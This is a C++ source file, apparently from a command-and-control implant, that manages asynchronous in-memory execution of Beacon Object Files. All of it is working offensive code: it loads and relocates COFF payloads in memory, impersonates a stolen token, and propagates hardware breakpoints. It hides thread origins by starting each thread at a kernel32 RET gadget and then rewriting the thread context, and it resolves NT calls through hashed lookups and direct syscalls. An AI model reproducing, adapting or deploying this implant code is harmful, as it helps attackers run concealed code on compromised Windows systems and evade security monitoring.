#include "Boffer.h"
#include "bof_loader.h"
#include "AmsiPatch.h"
#include "ProcLoader.h"
#include "Syscalls.h"
#include "utils.h"

Boffer* g_AsyncBofManager = NULL;

__declspec(thread) AsyncBofContext* tls_CurrentBofContext = nullptr;

extern HANDLE g_StoredToken;

void* Boffer::operator new(size_t sz)
{
    return MemAllocLocal(sz);
}

void Boffer::operator delete(void* p) noexcept
{
    MemFreeLocal(&p, sizeof(Boffer));
}

Boffer::Boffer()
{
    this->wakeupEvent = NULL;
}

Boffer::~Boffer()
{
    if (this->wakeupEvent) {
        ApiNt->NtClose(this->wakeupEvent);
        this->wakeupEvent = NULL;
    }
    ApiWin->DeleteCriticalSection(&this->managerLock);
}

BOOL Boffer::Initialize()
{
    this->wakeupEvent = ApiWin->CreateEventA(NULL, TRUE, FALSE, NULL);
    if (!this->wakeupEvent)
        return FALSE;
    
    ApiWin->InitializeCriticalSection(&this->managerLock);
    return TRUE;
}

AsyncBofContext* Boffer::CreateAsyncBof(ULONG taskId, CHAR* entryName, BYTE* coffFile, ULONG coffFileSize, BYTE* args, ULONG argsSize)
{
    AsyncBofContext* ctx = (AsyncBofContext*)MemAllocLocal(sizeof(AsyncBofContext));
    if (!ctx)
        return NULL;
    
    memset(ctx, 0, sizeof(AsyncBofContext));
    
    ctx->taskId = taskId;
    ctx->state = ASYNC_BOF_STATE_PENDING;
    
    ctx->coffFile = (BYTE*)MemAllocLocal(coffFileSize);
    if (!ctx->coffFile) {
        MemFreeLocal((LPVOID*)&ctx, sizeof(AsyncBofContext));
        return NULL;
    }
    memcpy(ctx->coffFile, coffFile, coffFileSize);
    ctx->coffFileSize = coffFileSize;
    
    if (args && argsSize > 0) {
        ctx->args = (BYTE*)MemAllocLocal(argsSize);
        if (!ctx->args) {
            MemFreeLocal((LPVOID*)&ctx->coffFile, coffFileSize);
            MemFreeLocal((LPVOID*)&ctx, sizeof(AsyncBofContext));
            return NULL;
        }
        memcpy(ctx->args, args, argsSize);
        ctx->argsSize = argsSize;
    }
    
    ULONG entryLen = StrLenA(entryName) + 1;
    ctx->entryName = (CHAR*)MemAllocLocal(entryLen);
    if (!ctx->entryName) {
        if (ctx->args)
            MemFreeLocal((LPVOID*)&ctx->args, argsSize);
        MemFreeLocal((LPVOID*)&ctx->coffFile, coffFileSize);
        MemFreeLocal((LPVOID*)&ctx, sizeof(AsyncBofContext));
        return NULL;
    }
    memcpy(ctx->entryName, entryName, entryLen);
    
    ctx->hStopEvent = ApiWin->CreateEventA(NULL, TRUE, FALSE, NULL);
    if (!ctx->hStopEvent) {
        MemFreeLocal((LPVOID*)&ctx->entryName, entryLen);
        if (ctx->args)
            MemFreeLocal((LPVOID*)&ctx->args, argsSize);
        MemFreeLocal((LPVOID*)&ctx->coffFile, coffFileSize);
        MemFreeLocal((LPVOID*)&ctx, sizeof(AsyncBofContext));
        return NULL;
    }
    
    ApiWin->InitializeCriticalSection(&ctx->outputLock);
    ctx->outputBuffer = new Packer();
    
    return ctx;
}

DWORD WINAPI AsyncBofThreadProc(LPVOID lpParameter)
{
    AsyncBofContext* ctx = (AsyncBofContext*)lpParameter;
    if (!ctx)
        return 1;
    
    tls_CurrentBofContext = ctx;
    
    if (g_StoredToken)
        ApiWin->ImpersonateLoggedOnUser(g_StoredToken);
    
    ctx->state = ASYNC_BOF_STATE_RUNNING;

    PropagateHwbpToCurrentThread();

    COF_HEADER* pHeader = (COF_HEADER*)ctx->coffFile;
    COF_SYMBOL* pSymbolTable = (COF_SYMBOL*)(ctx->coffFile + pHeader->PointerToSymbolTable);

    BOOL result = AllocateSections(ctx->coffFile, pHeader, ctx->mapSections, &ctx->singleBase, &ctx->singleSize);
    if (!result) {
        ctx->state = ASYNC_BOF_STATE_FINISHED;
        tls_CurrentBofContext = NULL;
        return 1;
    }

    {
        SIZE_T mfSize = MAP_FUNCTIONS_SIZE;
        PVOID mfBase = (PVOID)((ULONG_PTR)ctx->singleBase + ctx->singleSize);
        NTSTATUS mfSt = Sys_NtAllocateVirtualMemory(
            (HANDLE)-1, &mfBase, 0, &mfSize,
            MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (NT_SUCCESS(mfSt)) {
            ctx->mapFunctions = (LPVOID*)mfBase;
            memset(ctx->mapFunctions, 0, MAP_FUNCTIONS_SIZE);
        } else {
            ctx->mapFunctions = (LPVOID*)ApiWin->LocalAlloc(LPTR, MAP_FUNCTIONS_SIZE);
        }
    }
    if (!ctx->mapFunctions) {
        CleanupSections(ctx->singleBase, ctx->singleSize, ctx->mapSections, MAX_SECTIONS);
        ctx->singleBase = NULL; ctx->singleSize = 0;
        ctx->state = ASYNC_BOF_STATE_FINISHED;
        tls_CurrentBofContext = NULL;
        return 1;
    }

    result = ProcessRelocations(ctx->coffFile, pHeader, ctx->mapSections, pSymbolTable, ctx->mapFunctions);
    if (!result) {
        PVOID mfPtr = ctx->mapFunctions;
        SIZE_T mfSz = 0;
        NTSTATUS mfFree = Sys_NtFreeVirtualMemory((HANDLE)-1, &mfPtr, &mfSz, MEM_RELEASE);
        if (!NT_SUCCESS(mfFree))
            ApiWin->LocalFree((HLOCAL)ctx->mapFunctions);
        ctx->mapFunctions = NULL;
        CleanupSections(ctx->singleBase, ctx->singleSize, ctx->mapSections, MAX_SECTIONS);
        ctx->singleBase = NULL; ctx->singleSize = 0;
        ctx->state = ASYNC_BOF_STATE_FINISHED;
        tls_CurrentBofContext = NULL;
        return 1;
    }

    ProtectSections(ctx->coffFile, pHeader, ctx->mapSections);

    if (ApiNt->NtFlushInstructionCache)
        ApiNt->NtFlushInstructionCache((HANDLE)-1, ctx->singleBase, (ULONG)ctx->singleSize);

    ApiWin->EnterCriticalSection(&ctx->outputLock);
    ctx->outputBuffer->Pack32(ctx->taskId);
    ctx->outputBuffer->Pack32(50);  // COMMAND_EXEC_BOF
    ctx->outputBuffer->Pack8(TRUE);
    ApiWin->LeaveCriticalSection(&ctx->outputLock);

    CHAR* entryFuncName = PrepareEntryName(ctx->entryName);
    if (entryFuncName) {
        ExecuteProc(entryFuncName, ctx->args, ctx->argsSize, pSymbolTable, pHeader, ctx->mapSections);
        FreeFunctionName(entryFuncName);
    }

    if (ctx->mapFunctions) {
        memset(ctx->mapFunctions, 0, MAP_FUNCTIONS_SIZE);
        PVOID mfPtr = ctx->mapFunctions;
        SIZE_T mfSz = 0;
        NTSTATUS mfFree = Sys_NtFreeVirtualMemory((HANDLE)-1, &mfPtr, &mfSz, MEM_RELEASE);
        if (!NT_SUCCESS(mfFree))
            ApiWin->LocalFree((HLOCAL)ctx->mapFunctions);
        ctx->mapFunctions = NULL;
    }
    CleanupSections(ctx->singleBase, ctx->singleSize, ctx->mapSections, MAX_SECTIONS);
    ctx->singleBase = NULL; ctx->singleSize = 0;

    ApiWin->EnterCriticalSection(&ctx->outputLock);
    ctx->outputBuffer->Pack32(ctx->taskId);
    ctx->outputBuffer->Pack32(50);  // COMMAND_EXEC_BOF
    ctx->outputBuffer->Pack8(FALSE);
    ApiWin->LeaveCriticalSection(&ctx->outputLock);

    ctx->state = ASYNC_BOF_STATE_FINISHED;
    tls_CurrentBofContext = NULL;
    
    if (g_AsyncBofManager)
        g_AsyncBofManager->SignalWakeup();
    
    return 0;
}

// (H) Find a RET (0xC3) gadget in kernel32 for thread start address masking
static PVOID FindRetGadget()
{
    HMODULE hK32 = GetModuleAddress(HASH_LIB_KERNEL32);
    if (!hK32) return NULL;
    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)hK32;
    PIMAGE_NT_HEADERS pNt  = (PIMAGE_NT_HEADERS)((PBYTE)hK32 + pDos->e_lfanew);
    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; i++) {
        if (pSec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) {
            PBYTE p = (PBYTE)hK32 + pSec[i].VirtualAddress;
            for (DWORD j = 0; j < pSec[i].Misc.VirtualSize; j++) {
                if (p[j] == 0xC3)
                    return (PVOID)(p + j);
            }
        }
    }
    return NULL;
}

BOOL Boffer::StartAsyncBof(AsyncBofContext* ctx)
{
    if (!ctx)
        return FALSE;

    ApiWin->EnterCriticalSection(&this->managerLock);

    // (H) Create thread suspended with start address in kernel32 (a RET gadget),
    //     then hijack its context to point to our actual entry before resuming.
    PVOID retGadget = FindRetGadget();
    if (retGadget) {
        ctx->hThread = ApiWin->CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)retGadget, ctx, CREATE_SUSPENDED, &ctx->threadId);
        if (ctx->hThread) {
            typedef NTSTATUS (NTAPI* fnNtGetContextThread)(HANDLE, PCONTEXT);
            typedef NTSTATUS (NTAPI* fnNtSetContextThread)(HANDLE, PCONTEXT);
            fnNtGetContextThread pGetCtx = (fnNtGetContextThread)
                GetSymbolAddress((HANDLE)SysModules->Ntdll, Djb2A((PUCHAR)"NtGetContextThread"));
            fnNtSetContextThread pSetCtx = (fnNtSetContextThread)
                GetSymbolAddress((HANDLE)SysModules->Ntdll, Djb2A((PUCHAR)"NtSetContextThread"));
            if (pGetCtx && pSetCtx) {
                CONTEXT tCtx = {};
                tCtx.ContextFlags = CONTEXT_FULL;
                pGetCtx(ctx->hThread, &tCtx);
#ifdef _WIN64
                tCtx.Rcx = (DWORD64)ctx;
                tCtx.Rip = (DWORD64)AsyncBofThreadProc;
#else
                tCtx.Eip = (DWORD)AsyncBofThreadProc;
                *(DWORD*)(tCtx.Esp + 4) = (DWORD)ctx;
#endif
                pSetCtx(ctx->hThread, &tCtx);
            }
            ApiWin->ResumeThread(ctx->hThread);
        }
    } else {
        ctx->hThread = ApiWin->CreateThread(NULL, 0, AsyncBofThreadProc, ctx, 0, &ctx->threadId);
    }

    if (!ctx->hThread) {
        ApiWin->LeaveCriticalSection(&this->managerLock);
        return FALSE;
    }

    this->asyncBofs.push_back(ctx);

    ApiWin->LeaveCriticalSection(&this->managerLock);
    return TRUE;
}

BOOL Boffer::StopAsyncBof(ULONG taskId)
{
    HANDLE hThread = NULL;
    BOOL   found = FALSE;

    ApiWin->EnterCriticalSection(&this->managerLock);
    
    for (size_t i = 0; i < this->asyncBofs.size(); i++) {
        if (this->asyncBofs[i]->taskId == taskId) {
            AsyncBofContext* ctx = this->asyncBofs[i];
            found = TRUE;
            if (ctx->state == ASYNC_BOF_STATE_RUNNING) {
                if (ctx->hStopEvent)
                    ApiWin->SetEvent(ctx->hStopEvent);
                hThread = ctx->hThread;
            }
            ctx->state = ASYNC_BOF_STATE_STOPPED;
            break;
        }
    }
    
    ApiWin->LeaveCriticalSection(&this->managerLock);

    if (!found)
        return FALSE;

    if (hThread) {
        DWORD waitResult = ApiWin->WaitForSingleObject(hThread, 3000);
        if (waitResult == WAIT_TIMEOUT)
            ApiNt->NtTerminateThread(hThread, 0);
    }

    return TRUE;
}

void Boffer::ProcessAsyncBofs(Packer* outPacker)
{
    if (!outPacker || this->asyncBofs.size() == 0)
        return;
    
    ApiWin->EnterCriticalSection(&this->managerLock);
    
    for (size_t i = 0; i < this->asyncBofs.size(); i++) {
        AsyncBofContext* ctx = this->asyncBofs[i];
        
        BOOL threadAlive = FALSE;
        if (ctx->hThread) {
            DWORD exitCode = 0;
            ApiWin->GetExitCodeThread(ctx->hThread, &exitCode);
            threadAlive = (exitCode == STILL_ACTIVE);
        }
        
        if (threadAlive) {
            if (ApiWin->TryEnterCriticalSection(&ctx->outputLock)) {
                if (ctx->outputBuffer && ctx->outputBuffer->datasize() > 0) {
                    outPacker->PackFlatBytes(ctx->outputBuffer->data(), ctx->outputBuffer->datasize());
                    ctx->outputBuffer->Clear(TRUE);
                }
                ApiWin->LeaveCriticalSection(&ctx->outputLock);
            }
        } else {
            if (ctx->outputBuffer && ctx->outputBuffer->datasize() > 0) {
                outPacker->PackFlatBytes(ctx->outputBuffer->data(), ctx->outputBuffer->datasize());
                ctx->outputBuffer->Clear(TRUE);
            }
            if (ctx->state == ASYNC_BOF_STATE_RUNNING)
                ctx->state = ASYNC_BOF_STATE_FINISHED;
        }
    }
    
    ApiWin->LeaveCriticalSection(&this->managerLock);
    
    CleanupFinishedBofs();
}

void Boffer::CleanupFinishedBofs()
{
    Vector<AsyncBofContext*> pending;

    ApiWin->EnterCriticalSection(&this->managerLock);
    
    for (size_t i = 0; i < this->asyncBofs.size(); i++) {
        AsyncBofContext* ctx = this->asyncBofs[i];
        if (ctx->state == ASYNC_BOF_STATE_FINISHED || ctx->state == ASYNC_BOF_STATE_STOPPED) {
            pending.push_back(ctx);
            this->asyncBofs.remove(i);
            --i;
        }
    }
    
    ApiWin->LeaveCriticalSection(&this->managerLock);

    for (size_t i = 0; i < pending.size(); i++)
        CleanupBofContext(pending[i]);

    pending.destroy();
}

void Boffer::CleanupBofContext(AsyncBofContext* ctx)
{
    if (!ctx)
        return;
    
    if (ctx->hThread) {
        ApiWin->WaitForSingleObject(ctx->hThread, 5000);
        DWORD exitCode = 0;
        ApiWin->GetExitCodeThread(ctx->hThread, &exitCode);
        if (exitCode == STILL_ACTIVE)
            ApiNt->NtTerminateThread(ctx->hThread, 0);
        ApiNt->NtClose(ctx->hThread);
        ctx->hThread = NULL;
    }
    
    if (ctx->hStopEvent) {
        ApiNt->NtClose(ctx->hStopEvent);
        ctx->hStopEvent = NULL;
    }
    
    if (ctx->mapFunctions) {
        memset(ctx->mapFunctions, 0, MAP_FUNCTIONS_SIZE);
        PVOID mfPtr = ctx->mapFunctions;
        SIZE_T mfSz = 0;
        NTSTATUS mfFree = Sys_NtFreeVirtualMemory((HANDLE)-1, &mfPtr, &mfSz, MEM_RELEASE);
        if (!NT_SUCCESS(mfFree))
            ApiWin->LocalFree((HLOCAL)ctx->mapFunctions);
        ctx->mapFunctions = NULL;
    }
    CleanupSections(ctx->singleBase, ctx->singleSize, ctx->mapSections, MAX_SECTIONS);
    ctx->singleBase = NULL; ctx->singleSize = 0;

    if (ctx->coffFile)
        MemFreeLocal((LPVOID*)&ctx->coffFile, ctx->coffFileSize);
    
    if (ctx->args)
        MemFreeLocal((LPVOID*)&ctx->args, ctx->argsSize);
    
    if (ctx->entryName)
        MemFreeLocal((LPVOID*)&ctx->entryName, StrLenA(ctx->entryName) + 1);

    ApiWin->DeleteCriticalSection(&ctx->outputLock);
    
    if (ctx->outputBuffer) {
        ctx->outputBuffer->Clear(FALSE);
        delete ctx->outputBuffer;
        ctx->outputBuffer = NULL;
    }
    
    MemFreeLocal((LPVOID*)&ctx, sizeof(AsyncBofContext));
}

AsyncBofContext* Boffer::FindBofByThreadId(DWORD threadId)
{
    ApiWin->EnterCriticalSection(&this->managerLock);
    
    AsyncBofContext* result = NULL;
    for (size_t i = 0; i < this->asyncBofs.size(); i++) {
        if (this->asyncBofs[i]->threadId == threadId) {
            result = this->asyncBofs[i];
            break;
        }
    }
    
    ApiWin->LeaveCriticalSection(&this->managerLock);
    return result;
}

HANDLE Boffer::GetWakeupEvent()
{
    return this->wakeupEvent;
}

void Boffer::SignalWakeup()
{
    if (this->wakeupEvent)
        ApiWin->SetEvent(this->wakeupEvent);
}

BOOL Boffer::HasActiveBofs()
{
    BOOL active = FALSE;
    if (ApiWin->TryEnterCriticalSection(&this->managerLock)) {
        for (size_t i = 0; i < this->asyncBofs.size(); i++) {
            ULONG st = this->asyncBofs[i]->state;
            if (st == ASYNC_BOF_STATE_PENDING || st == ASYNC_BOF_STATE_RUNNING) {
                active = TRUE;
                break;
            }
        }
        ApiWin->LeaveCriticalSection(&this->managerLock);
    } else {
        active = TRUE;
    }
    return active;
}
